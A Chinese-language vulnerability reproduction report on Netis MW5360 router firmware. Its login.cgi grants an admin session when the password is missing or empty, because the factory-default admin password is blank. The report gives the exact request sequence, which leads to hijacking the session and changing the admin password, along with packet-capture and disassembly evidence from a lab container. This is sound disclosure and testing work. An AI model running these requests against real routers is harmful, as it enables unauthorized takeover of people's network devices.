# VULN-mw5360-12-empty-password-login —— Netis MW5360 V1.0.1.7563 缺失/空口令登录直接发放管理员会话（复现报告）

## 1. 结论

**复现结果：PASS**

出厂默认 MIB 里管理员口令（apmib oid 0x15e）为空。`login.cgi` 的 handler（0x421858）先把口令
缓冲区 `memset` 成空串，只有 `get_form_value(params,"password")` 非空才调用 `Base64decode`；
参数缺失时缓冲区保持 `""`，随后 `strcmp("", stored)` 比较为空==空 → 调用 `set_login_time()`
（0x421680）发一个 31 字符 session。因此一个**不带任何口令参数**的 `GET /cgi-bin/login.cgi`
就返回 `["SUCCESS", "<31 字符 session>"]`。把这个 session 作为 `Cookie: session=<sid>`
回放，`skk_get.cgi app=routerState` 的 `login_flag` 从 `"0"` 变成 `"1"`，且该 session 被
`skk_set.cgi` 接受用于改写管理员口令。

- 证据：`evidence/VULN-mw5360-12-empty-password-login.pcap`
- 帧数：116
- sha256：`577ef4ab87fb8a550436ced659dddd2d95cc3e42c7ff776702b8cd7986cb608e`
- nonce：`RV-4168cbb69b76bbaa33d9bc67`（PCAP 原始字节中出现 7 次）
- 本次运行拿到的 session：`NvVK1xj0TkuehbTi2IxrsoTMOjFNJTF`（`Cookie: session=...` 回放 2 次，
  见 §5.1 tshark 输出）
- CVSS 3.1：`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8 Critical**
  （默认凭证/空口令 → 无需认证拿到管理员会话，机密性与完整性均 High）

## 2. 前置条件与边界

- **前置条件**：出厂默认 MIB（管理员口令为空）。这是镜像启动后的默认状态 —— 不需要任何配置。
- `login.cgi` 是 flags==2 的免登录表项，所以未登录也能调用；触发这一步只需要一个不带 `password`
  参数的 GET。`password=`（空串）同样返回 SUCCESS（已作为第 3b 项断言）。
- 该条与 `VULN-mw5360-11-unauth-passwd-change`（`skk_set.cgi` 完全无 session 也能进 handler）
  互相独立：本条走的是 `login.cgi` 的比对逻辑 + 出厂空口令，不依赖 `IGD_GetCgiHandler` 的
  flags==1 旁路（第 4 步 `login_flag` 变 1 用的 `skk_get.cgi` 是 flags==2 的公共表项）。
- 边界：如果管理员口令被设置成非空（例如经 UI 改过口令），`login.cgi` 缺失参数会返回 `["21"]`，
  本条不再成立（对照实验见 §6）。
- 未做：口令强度/other login surface（`login_app.cgi`）的检查；`login_exit` 是否清 session
  未在本条范围。

## 3. 复现环境

- 镜像：`netis-mw5360:1.0.1.7563`（tag 自发现），digest
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：`netis.cgi.mips` sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
- 启动：`docker run -itdP --name mw5360_auth <image>`（只发布 80/tcp），本轮端口 `56223`
- 观测：宿主机 `lo0` 抓包（`tcp port 56223`），PoC 走 127.0.0.1，禁用 HTTP 代理。

## 4. 可重跑步骤

```bash
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_auth "$IMG"
PORT=$(docker port mw5360_auth 80/tcp | sed 's/.*://')
# 等 /login.html 返回 200 后：
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash /Users/xuan/SEC/yixuan_skills/vul/kit/scripts/repro-verify.sh \
    poc/vuln-mw5360-12-empty-password-login.py \
    --target http://127.0.0.1:$PORT \
    --cve VULN-mw5360-12-empty-password-login \
    --iface lo0 --capture-port $PORT --max-secs 30 --json
```

PoC 的最后一步会改掉管理员口令，所以每轮验证要**全新容器**；同 nonce 复跑用

```bash
bash /Users/xuan/SEC/yixuan_skills/vul/kit/scripts/repro-verify.sh \
  poc/vuln-mw5360-12-empty-password-login.py --target http://127.0.0.1:$PORT2 \
  --cve VULN-mw5360-12-empty-password-login --nonce RV-4168cbb69b76bbaa33d9bc67 \
  --update-manifest
```

## 5. 判定依据

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-12-empty-password-login.pcap`，116 帧，sha256 见 §1
- nonce `RV-4168cbb69b76bbaa33d9bc67` 在 PCAP 原始字节中出现 7 次
- `tshark -r ... -Y 'http.request' -T fields -e frame.number -e http.request.method -e http.request.uri`：

```
  5  GET   /cgi-bin/login.cgi?password=V3JvbmdQYXNzLVJWLTQxNjhjYmI2OWI3NmJiYWEzM2Q5YmM2Nw%3D%3D
 17  GET   /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState
 43  GET   /cgi-bin/login.cgi
 55  GET   /cgi-bin/login.cgi?password=
 67  GET   /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState
 96  POST  /cgi-bin/skk_set.cgi
109  GET   /cgi-bin/login.cgi?password=U2Vzc1B3LVJWLTQxNjhjYmI2OWI3NmJiYWEzM2Q5YmM2Nw%3D%3D
```

- `Cookie: session=<sid>` 只在帧 67 和 96 的两个请求出现：
  `session=NvVK1xj0TkuehbTi2IxrsoTMOjFNJTF`（31 字符）。
- 第 43 帧的 `GET /cgi-bin/login.cgi` 没有任何口令参数 —— 这是触发请求。

### 5.2 PoC 断言（`repro-verify.sh --json` 判 PASS，exit_code=0）

```
[PASS] control: login with a wrong password is rejected      -> ["21"]
[PASS] control: no cookie -> login_flag=0                     -> {"login_flag":"0", ...}
[PASS] trigger: login.cgi with no password parameter -> SUCCESS + session
[PASS] trigger: login.cgi?password= (empty) -> SUCCESS + session
[PASS] verify: session cookie flips routerState login_flag to 1
[PASS] verify: with the session cookie admin password change is accepted and logs in
```

### 5.3 关键响应字节

```
GET /cgi-bin/login.cgi            -> 200 ["SUCCESS", "<31 字符 session>"]
GET /cgi-bin/skk_get.cgi?...routerState               (无 Cookie) -> "login_flag":"0"
GET /cgi-bin/skk_get.cgi?...routerState (Cookie: session=<sid>)     -> "login_flag":"1"
POST /cgi-bin/skk_set.cgi ...passwd_set=passwd_set (Cookie: session=<sid>) -> ["SUCCESS"]
GET /cgi-bin/login.cgi?password=<b64(新口令)>            -> ["SUCCESS", ...]
```

### 5.4 静态依据（`netis.cgi.mips`，MIPS32-LE，base 0x400000）

- `login` 0x421858：`memset(buf,0,0x40)` → `get_form_value(params,"password")`（字符串
  `password` @0x43-0x6cd4 一带，见 0x4218fc 的 `lui/addiu`）→ 非空才 `Base64decode`
  （0x429... plt）→ `apmib_get(0x15e, stored)` → `strcmp(buf, stored)` → 相等则
  `set_login_time()` 0x421680 并 `printf("[\"SUCCESS\", \"%s\"]")`；不等打印 `["21"]`。
- `check_login` 0x4214fc：`get_session()` → `login_flag` 清零 → `is_cclient()`（getenv
  `cclient`，未设置→0）→ 无 session 直接返回 → 否则在 `netis_share_data` 的 32 个槽里
  `strcmp(sid)` 且 `getRouterUpTime()-槽time < 0x384`(900s) 才置 `login_flag=1`。
- `skk_get` 0x413720 → `loop_get`，`routerState` 输出里带 `login_flag` 字段（读 0x440ac0），
  因此可作为「是否被认作已登录」的可观测输出。
- `skk_get.cgi` 是 flags==2 的公共表项，未登录也可调用（`IGD_GetCgiHandler` 0x407900 的
  `flags & 2` 分支），所以 `login_flag` 的 0→1 不是靠 `skk_set` 的旁路。

## 6. 对照表

| 步骤 | 请求 | 结果 | 说明 |
|---|---|---|---|
| 对照 1 | `login.cgi?password=<b64(错误口令)>` | `["21"]` | 校验不是「什么都放行」 |
| 对照 2 | `skk_get routerState`（无 Cookie） | `"login_flag":"0"` | 匿名态 |
| 触发 | `GET login.cgi`（无 password 参数） | `["SUCCESS", <session>]` | 空口令通过 strcmp |
| 触发 2 | `GET login.cgi?password=` | `["SUCCESS", ...]` | 空串同样通过 |
| 验证 | `skk_get routerState` + `Cookie: session=<sid>` | `"login_flag":"1"` | session 被 check_login 接受 |
| 验证 | `skk_set passwd_set` + 该 Cookie | `["SUCCESS"]`，随后新口令可登录 | session 是管理员会话 |
| 边界 | 口令已被设置为非空后 `GET login.cgi` | `["21"]` | 本条的默认空口令前置条件 |

## 7. 没测的部分 / 边界

- 默认口令为空是出厂的 MIB 状态；设备若经 UI 设过口令，本条（缺失参数登录）不再成功（已实测
  `["21"]`）。`VULN-mw5360-11`（`skk_set.cgi` 完全无 session）不受此限制。
- 未测 `login_app.cgi` 的登录面、`login_exit.cgi` 是否真的清 session、session 超时/共享槽
  的进一步绕过（另条线索）。
- 未在 WAN 侧验证可达性（实验室容器只映射 80/tcp 到宿主）。
- 未测试 session token 的可预测性（本轮未展开）。

## 8. 参考

- PoC：`poc/vuln-mw5360-12-empty-password-login.py`
- 证据：`evidence/VULN-mw5360-12-empty-password-login.pcap`
- 相邻条目：`VULN-mw5360-11-unauth-passwd-change`（`skk_set.cgi` 未授权写口令，与本条独立）
